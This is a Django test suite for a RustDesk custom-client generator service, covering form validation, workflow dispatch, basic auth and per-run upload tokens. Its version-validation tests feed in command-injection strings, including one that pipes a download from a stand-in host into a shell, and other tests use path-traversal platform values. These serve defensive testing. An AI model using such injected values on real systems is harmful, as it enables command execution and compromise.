import base64
import json
import os
import tempfile
from unittest import mock

import pyzipper
from django.conf import settings
from django.test import Client, RequestFactory, SimpleTestCase, TestCase, override_settings

from .api_views import validate_generate_params
from .advanced_keys import ADVANCED_KEYS
from .forms import GenerateForm
from .views import get_full_url, _norm_hex_color, _run_token


class ThemeColorValidationTests(SimpleTestCase):
    base = {
        'platform': 'windows',
        'version': '1.5.3',
        'exename': 'client',
        'direction': 'both',
        'installation': 'installationY',
        'settings': 'settingsY',
        'theme': 'system',
        'themeDorO': 'default',
        'passApproveMode': 'password-click',
        'permissionsType': 'custom',
    }

    def _form(self, **overrides):
        data = dict(self.base)
        data.update(overrides)
        return GenerateForm(data)

    def test_theme_colors_accept_hash_or_bare_hex(self):
        form = self._form(themeColor='ff8800', themeSurfaceLight='#FFF6E9')
        self.assertTrue(form.is_valid(), form.errors)
        self.assertEqual(form.cleaned_data['themeColor'], '#FF8800')
        self.assertEqual(form.cleaned_data['themeSurfaceLight'], '#FFF6E9')

    def test_blank_theme_color_means_stock(self):
        form = self._form(themeColor='', themeSurfaceDark='   ')
        self.assertTrue(form.is_valid(), form.errors)
        self.assertEqual(form.cleaned_data['themeColor'], '')
        self.assertEqual(form.cleaned_data['themeSurfaceDark'], '')

    def test_bad_theme_color_is_rejected(self):
        for value in ('red', '#ff880', '#gg8800', '#ff8800ff'):
            with self.subTest(value=value):
                form = self._form(themeColor=value)
                self.assertFalse(form.is_valid())
                self.assertIn('themeColor', form.errors)

    def test_api_normalizes_theme_colors(self):
        data = dict(self.base)
        data.update({
            'themeColor': 'ff8800',
            'themeSurfaceLight': '#FFF6E9',
            'themeSurfaceDark': '',
            'themeMeColor': '#00AA66',
        })
        cleaned, errors = validate_generate_params(data)
        self.assertEqual(errors, {})
        self.assertEqual(cleaned['themeColor'], '#FF8800')
        self.assertEqual(cleaned['themeSurfaceLight'], '#FFF6E9')
        self.assertEqual(cleaned['themeSurfaceDark'], '')
        self.assertEqual(cleaned['themeMeColor'], '#00AA66')

    def test_api_rejects_bad_theme_color(self):
        data = dict(self.base)
        data['themeMeColor'] = 'green'
        _, errors = validate_generate_params(data)
        self.assertIn('themeMeColor', errors)

    def test_norm_hex_color(self):
        self.assertEqual(_norm_hex_color('ff8800'), '#FF8800')
        self.assertEqual(_norm_hex_color('#ff8800'), '#FF8800')
        self.assertEqual(_norm_hex_color(''), '')
        self.assertEqual(_norm_hex_color('nope'), '')

    def test_verification_method_defaults_to_both(self):
        form = self._form()
        self.assertTrue(form.is_valid(), form.errors)
        self.assertEqual(form.cleaned_data['verificationMethod'], 'use-both-passwords')

    def test_verification_method_accepts_one_time(self):
        form = self._form(verificationMethod='use-temporary-password')
        self.assertTrue(form.is_valid(), form.errors)
        self.assertEqual(
            form.cleaned_data['verificationMethod'], 'use-temporary-password')

    def test_api_verification_method_defaults_to_both(self):
        cleaned, errors = validate_generate_params(dict(self.base))
        self.assertEqual(errors, {})
        self.assertEqual(cleaned['verificationMethod'], 'use-both-passwords')


class GetFullUrlTests(SimpleTestCase):
    def setUp(self):
        self.request = RequestFactory().get('/', HTTP_HOST='127.0.0.1:8000')

    @override_settings(GENURL='', PROTOCOL='https')
    def test_uses_request_host_without_genurl(self):
        self.assertEqual(get_full_url(self.request), 'https://127.0.0.1:8000')

    @override_settings(GENURL='https://rdgen.example.com:4433/', PROTOCOL='https')
    def test_uses_genurl(self):
        self.assertEqual(get_full_url(self.request), 'https://rdgen.example.com:4433')

    @override_settings(GENURL='rdgen.example.com:8000', PROTOCOL='http')
    def test_adds_protocol_to_genurl_without_one(self):
        self.assertEqual(get_full_url(self.request), 'http://rdgen.example.com:8000')


@override_settings(GENURL='https://rdgen.example.com', PROTOCOL='https',
                   RDGEN_BASIC_USER='', RDGEN_BASIC_PASSWORD='', RDGEN_ALLOW_OPEN_UI='1')
class GeneratorViewTests(TestCase):
    def setUp(self):
        cwd = os.getcwd()
        tmp = tempfile.TemporaryDirectory()
        os.chdir(tmp.name)
        self.addCleanup(tmp.cleanup)
        self.addCleanup(os.chdir, cwd)

    def test_workflow_downloads_zip_from_genurl(self):
        github = mock.Mock(status_code=200)
        github.json.return_value = {'workflow_run_id': 1, 'html_url': ''}
        with mock.patch('rdgenerator.views.requests.post', return_value=github) as post:
            self.client.post('/generator', {
                'platform': 'windows',
                'version': '1.5.3',
                'exename': 'client',
                'direction': 'both',
                'installation': 'installationY',
                'settings': 'settingsY',
                'theme': 'system',
                'themeDorO': 'default',
                'passApproveMode': 'password-click',
                'permissionsType': 'custom',
            }, HTTP_HOST='127.0.0.1')

        post.assert_called_once()
        dispatch_inputs = post.call_args.kwargs['json']['inputs']
        # Default when form omits appname — used by workflow run-name.
        self.assertEqual(dispatch_inputs['appname'], 'rustdesk')
        zip_url = json.loads(dispatch_inputs['zip_url'])
        self.assertEqual(zip_url['url'], 'https://rdgen.example.com')

        # The generated custom_.txt must hide RustDesk's "Powered by" link
        # through the built-in option, not by rewriting the translation.
        zip_path = os.path.join('temp_zips', zip_url['file'])
        with pyzipper.AESZipFile(zip_path) as zf:
            zf.setpassword(settings.ZIP_PASSWORD.encode())
            secrets = json.loads(zf.read('secrets.json'))
        # Per-run upload token travels inside the encrypted secrets.json
        # (decrypt-secrets exports it as env `token` for the workflow).
        self.assertEqual(secrets['token'], _run_token(secrets['uuid']))
        custom = json.loads(base64.b64decode(secrets['custom']))
        self.assertEqual(custom['override-settings']['hide-powered-by-me'], 'Y')
        self.assertEqual(
            custom['default-settings']['verification-method'],
            'use-both-passwords')


class AdvancedKeysCatalogTests(SimpleTestCase):
    def test_catalog_entries_are_complete_and_unique(self):
        keys = [item['key'] for item in ADVANCED_KEYS]
        self.assertEqual(len(keys), len(set(keys)), 'duplicate advanced settings key')
        for item in ADVANCED_KEYS:
            for field in ('group', 'key', 'values', 'default', 'sample', 'hint'):
                self.assertIn(field, item, f'{item.get("key", "?")} is missing {field}')
            self.assertNotIn('=', item['key'], 'key must be a bare option name')

    def test_owned_sections_match_the_form(self):
        sections = {'General', 'Security', 'Permissions', 'Visual', 'Other'}
        for item in ADVANCED_KEYS:
            if item.get('owned'):
                self.assertIn(item['owned'], sections, item['key'])


class AppVersionValidationTests(SimpleTestCase):
    base = {
        'platform': 'windows',
        'version': '1.5.3',
        'exename': 'client',
        'direction': 'both',
        'installation': 'installationY',
        'settings': 'settingsY',
        'theme': 'system',
        'themeDorO': 'default',
        'passApproveMode': 'password-click',
        'permissionsType': 'custom',
    }

    def test_api_accepts_plain_versions(self):
        for value in ('', '1.5.3', '1.5.3-tidrax_2'):
            _, errors = validate_generate_params(dict(self.base, app_version=value))
            self.assertNotIn('app_version', errors, value)

    def test_api_rejects_shell_metacharacters(self):
        for value in ('1.0"; curl evil|sh #', "1.0'$(id)", '1.0\n2', '1 0', 'a' * 33, '`id`'):
            _, errors = validate_generate_params(dict(self.base, app_version=value))
            self.assertIn('app_version', errors, repr(value))

    def test_core_rejects_bad_app_version(self):
        from .views import generate_custom_client
        result = generate_custom_client({'app_version': '1.0"; id #'}, 'https://x.example')
        self.assertFalse(result['success'])
        self.assertEqual(result['status_code'], 400)


@override_settings(RDGEN_BASIC_USER='u', RDGEN_BASIC_PASSWORD='p', RDGEN_ALLOW_OPEN_UI='0',
                   GHUSER='gh', REPONAME='rdgen', GHBRANCH='master', GHBEARER='tok')
class StartghSecurityTests(TestCase):
    auth = 'Basic ' + base64.b64encode(b'u:p').decode()

    def _post(self, body, auth=True):
        extra = {'HTTP_AUTHORIZATION': self.auth} if auth else {}
        return self.client.post('/startgh', json.dumps(body),
                                content_type='application/json', **extra)

    def test_startgh_requires_basic_auth(self):
        with mock.patch('rdgenerator.views.requests.post') as post:
            self.assertEqual(self._post({'platform': 'windows'}, auth=False).status_code, 401)
        post.assert_not_called()

    def test_updategh_requires_basic_auth(self):
        resp = self.client.post('/updategh', json.dumps({'uuid': 'x', 'status': 'success'}),
                                content_type='application/json')
        self.assertEqual(resp.status_code, 401)

    def test_creategh_requires_basic_auth(self):
        self.assertEqual(self.client.get('/creategh').status_code, 401)

    def test_startgh_rejects_unknown_platform(self):
        with mock.patch('rdgenerator.views.requests.post') as post:
            for platform in ('../../x', 'windows/../..', 'bsd', None, ''):
                self.assertEqual(self._post({'platform': platform}).status_code, 400, platform)
        post.assert_not_called()

    def test_startgh_dispatches_known_platform(self):
        with mock.patch('rdgenerator.views.requests.post') as post:
            resp = self._post({'platform': 'linux'})
        self.assertEqual(resp.status_code, 204)
        self.assertIn('/workflows/generator-linux.yml/dispatches', post.call_args.args[0])

    def test_public_callbacks_stay_open(self):
        # Artifact retrieval used by GitHub Actions / portal must not need Basic Auth.
        # Missing params may 4xx/5xx inside the view; what matters is that the
        # Basic Auth middleware does not answer 401.
        client = Client(raise_request_exception=False)
        self.assertEqual(client.get('/healthz').status_code, 200)
        for path in ('/check_for_file', '/get_png', '/get_zip', '/download',
                     '/save_custom_client', '/cleanzip'):
            self.assertNotEqual(client.get(path).status_code, 401, path)


@override_settings(RDGEN_BASIC_USER='u', RDGEN_BASIC_PASSWORD='p', RDGEN_ALLOW_OPEN_UI='0',
                   RDGEN_RUN_TOKEN_ENFORCE='1')
class SaveCustomClientTokenTests(TestCase):
    UUID = '11111111-2222-3333-4444-555555555555'
    OTHER = '99999999-2222-3333-4444-555555555555'

    def setUp(self):
        cwd = os.getcwd()
        tmp = tempfile.TemporaryDirectory()
        os.chdir(tmp.name)
        self.addCleanup(tmp.cleanup)
        self.addCleanup(os.chdir, cwd)

    def _upload(self, token=None, uuid=None, name='client.exe'):
        from django.core.files.uploadedfile import SimpleUploadedFile
        extra = {'HTTP_AUTHORIZATION': 'Bearer ' + token} if token is not None else {}
        return self.client.post('/save_custom_client', {
            'file': SimpleUploadedFile(name, b'binary'),
            'uuid': uuid or self.UUID,
        }, **extra)

    def test_valid_token_saves_file(self):
        resp = self._upload(token=_run_token(self.UUID))
        self.assertEqual(resp.status_code, 200)
        with open(os.path.join('exe', self.UUID, 'client.exe'), 'rb') as f:
            self.assertEqual(f.read(), b'binary')

    def test_missing_token_rejected(self):
        self.assertEqual(self._upload().status_code, 403)
        self.assertFalse(os.path.exists(os.path.join('exe', self.UUID)))

    def test_wrong_token_rejected(self):
        self.assertEqual(self._upload(token='nope').status_code, 403)
        self.assertEqual(self._upload(token='').status_code, 403)

    def test_token_of_other_run_rejected(self):
        self.assertEqual(self._upload(token=_run_token(self.OTHER)).status_code, 403)
        self.assertFalse(os.path.exists(os.path.join('exe', self.UUID)))

    def test_bad_requests_do_not_crash(self):
        self.assertEqual(self.client.get('/save_custom_client').status_code, 405)
        self.assertEqual(self.client.post('/save_custom_client', {'uuid': self.UUID}).status_code, 400)

    @override_settings(RDGEN_RUN_TOKEN_ENFORCE='0')
    def test_enforcement_can_be_disabled_temporarily(self):
        self.assertEqual(self._upload().status_code, 200)

    def test_does_not_need_basic_auth(self):
        # GitHub Actions has no Basic credentials: the run token is the credential.
        resp = self._upload(token=_run_token(self.UUID))
        self.assertNotEqual(resp.status_code, 401)
